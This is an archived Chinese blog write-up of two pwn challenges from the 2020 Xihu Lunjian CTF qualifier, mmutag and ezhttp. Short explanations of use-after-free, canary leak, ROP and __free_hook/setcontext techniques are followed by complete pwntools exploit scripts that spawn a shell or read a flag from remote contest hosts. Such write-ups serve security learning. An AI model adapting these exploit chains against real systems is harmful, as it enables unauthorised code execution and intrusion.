---
title: 2020西湖论剑线上初赛-WP
author: nuoye
blog_name: nuoye's blog
blog_url: https://nuoye-blog.github.io/
source_url: https://nuoye-blog.github.io/2020/10/25/e669e7b9
published_at: '2020-10-25'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- ctf
- WP
- PWN
summary: PWNmmutag最开始会给出栈地址，存在uaf漏洞，并且这里存在栈漏洞： 可以泄漏出canary。 利用uaf申请到栈上，即可劫持返回地址进行rop操作，leak出libc的地址即可用system进行getshell了。 123456789101112131415161718192021222324252627282...
license: 版权归原作者所有
content_hash: sha256:b8abd9e7380aa58586b1715dcd684a81fbb8e9e942462efa9d43ec1ac3cee79f
---

> **原文标题**：2020西湖论剑线上初赛-WP
> **作者 / 博客**：nuoye（[nuoye's blog](https://nuoye-blog.github.io/)）
> **原文链接**：<https://nuoye-blog.github.io/2020/10/25/e669e7b9>
> **发布日期**：2020-10-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## PWN

### mmutag

最开始会给出栈地址，存在uaf漏洞，并且这里存在栈漏洞：

![image-20201025210650080](./images/01.webp)

可以泄漏出canary。

利用uaf申请到栈上，即可劫持返回地址进行rop操作，leak出libc的地址即可用system进行getshell了。

```python
from pwn import *
p = process("./mmutag")
p = remote("183.129.189.62",60104)
libc = ELF("mmutag").libc
def input_i(data):
	p.recvuntil("please input your choice:")
	p.sendline("1")
	p.recvuntil('please input your introduce ')
	p.send(data)
def add(idx,data):
	p.recvuntil('please input your choise:')
	p.sendline('1')
	p.recvuntil('please input your id:')
	p.sendline(str(idx))
	p.recvuntil('input your content')
	p.send(data)
def free(idx):
	p.recvuntil('please input your choise:')
	p.sendline('2')
	p.recvuntil('please input your id:')
	p.sendline(str(idx))
def show(data):
	p.recvuntil('please input your choise:')
	p.sendline('3')
	p.send(data)
def exit1():
	p.recvuntil('please input your choise:\n')
	p.sendline('4')
p.recvuntil("please input you name:")
p.send("aaa")
p.recvuntil("0x")
stack = int(p.recv(12),16)
print hex(stack)

p.recvuntil("please input your choice:\n")
p.sendline("2")

show('b'*0x19)
p.recvuntil("b"*0x18)
canary = u64(p.recv(8))-0x62
print hex(canary)
show(p64(0)+p64(0x7f)+p64(0)+p64(canary))

add(1,'aaaa')
add(2,'aaaa')
free(1)
free(2)
free(1)
add(3,p64(stack -0x40))
add(4,'aaaa')
add(5,'aaaa')
puts_plt = 0x4006B0
puts_got = 0x602020
pop_rdi = 0x0000000000400d23
pop_rsi_r15 = 0x0000000000400d21
read_plt = 0x4006F0

payload = p64(0)+p64(canary)+p64(0)
payload += p64(0x400D1A)
payload += p64(0)
payload += p64(1)
payload += p64(stack+0x28)
payload += p64(0x200)
payload += p64(stack +0x20)
payload += p64(0)
payload += p64(0x400D00)
payload += p64(read_plt)
add(6,payload)

exit1()
payload = ''
payload += p64(pop_rdi)
payload += p64(puts_got)
payload += p64(puts_plt)

payload += p64(0x400D1A)
payload += p64(0)
payload += p64(1)
payload += p64(stack+0x78)
payload += p64(0x200)
payload += p64(stack+0x70)
payload += p64(0)
payload += p64(0x400D00)
payload += p64(read_plt)
#gdb.attach(p,'b *0x400D1A')
p.send(payload)
libc.address = u64(p.recv(6)+'\x00\x00')-libc.sym['puts']
print hex(libc.address)
p.send(p64(pop_rdi)+p64(libc.search("/bin/sh").next())+p64(libc.sym['system']))

p.interactive()
```

### ezhttp

套了web的堆题，存在uaf漏洞。

结合unsortbin进行io_leak，接着修改`__free_hook`为`setcontext`，利用`sys_rt_sigprocmask`系统调用劫持程序流程，从而进行orw读取flag。

```python
#1/16
from pwn import *
p = process("./ezhttp",env={"LD_PRELOAD":'./libc-2.27.so'})
p = remote("183.129.189.61",53102)
libc = ELF("./libc-2.27.so")
#context.log_level = 'debug'
def add(data):
	p.recvuntil("======= Send Http packet to me: ========")
	p.send('''
	POST /create /
	Cookie: user=admin
	token: \x0d
	\r\n\r\ncontent='''+data+'''
	''')
def free(idx):
	p.recvuntil("======= Send Http packet to me: ========")
	payload = '''
	POST /del /
	Cookie: user=admin
	token: \x0d
	\r\n\r\nindex='''+str(idx)+'''
	'''
	p.send(payload)
def edit(idx,data):
	p.recvuntil("======= Send Http packet to me: ========")
	p.send('''
	POST /edit /
	Cookie: user=admin
	token: \x0d
	\r\n\r\nindex='''+str(idx)+'''&content='''+data+'''
	''')
def add2(data):
	sleep(1)
	p.send('''
	POST /create /
	Cookie: user=admin
	token: \x0d
	\r\n\r\ncontent='''+data+'''
	''')
def free2(idx):
	sleep(1)
	payload = '''
	POST /del /
	Cookie: user=admin
	token: \x0d
	\r\n\r\nindex='''+str(idx)+'''
	'''
	p.send(payload)
def edit2(idx,data):
	sleep(1)
	p.send('''
	POST /edit /
	Cookie: user=admin
	token: \x0d
	\r\n\r\nindex='''+str(idx)+'''&content='''+data+'''
	''')
libc.address = 0x00007ffff79e2000
add('a'*0xf0)
p.recvuntil("Your gift: 0x")
heap = int(p.recv(12),16)
print hex(heap)
add('a'*0x12)
add('a'*0x100)
for i in range(8):
	free(0)
print hex(libc.sym['__free_hook'])
print hex(libc.sym['__malloc_hook'])
print hex(libc.sym['setcontext'])
free(1)
free(1)
free(1)
add(p64(heap-0x10)[:6])
add(p64(heap-0x10)[:6])
add('a'*0x10+'\x80\xe7')
#add(p64(heap)[:6])
free(1)
free(1)
free(1)
free(1)
add(p64(heap)[:6])
add('\x00')
add('\x00')

add('\xe3')

edit(5,'a'*0x10+'\x60\xe7')
free(1)
free(1)
free(1)
free(1)
add(p64(heap)[:6])
add('\x00')
add('\x00')
add(p64(0xfbad1801)[:6])
edit(9,'\x00')
p.recvuntil(p64(0xfbad1801))
libc.address = u64(p.recv(8))-0x3EC7E3
print hex(libc.address)
free(1)
free(1)
edit(3,p64(libc.sym['__free_hook'])[:6])
add(p64(0)[:6])
add(p64(libc.sym['setcontext'])[:6])
pop_rax = 0x0000000000043a78 +libc.address
pop_rdi = 0x000000000002155f +libc.address
pop_rsi = 0x0000000000023e8a +libc.address
pop_rdx = 0x0000000000001b96 +libc.address
pop_rsi_rbp = 0x000000000007dd9e +libc.address
syscall = 0x00000000000013c0 +libc.address
syscall = 0x11B957 +libc.address
payload = './flag'.ljust(0x8,'\x00')
payload += p64(pop_rdi)
payload += p64(heap+0x120)
payload += p64(pop_rsi)
payload += p64(4)
payload += p64(pop_rdx)
payload += p64(4)
payload += p64(pop_rax)
payload += p64(2)
payload += p64(syscall)

payload += p64(pop_rdi)
payload += p64(4)
payload += p64(pop_rsi)
payload += p64(heap+0x500)
payload += p64(pop_rdx)
payload += p64(0x100)
payload += p64(pop_rax)
payload += p64(0)
payload += p64(syscall)
payload += p64(pop_rsi_rbp)
payload += p64(heap+0x130)
payload += p64(pop_rdi)
payload += p64(pop_rdi+1)

payload += p64(pop_rdi)
payload += p64(1)
payload += p64(pop_rdx)
payload += p64(0x100)
payload += p64(pop_rsi)
payload += p64(heap+0x500)
payload += p64(pop_rax)
payload += p64(1)
payload += p64(syscall)
print hex(len(payload))
edit(2,payload)
#gdb.attach(p,'b free')
free(2)
p.interactive()
```
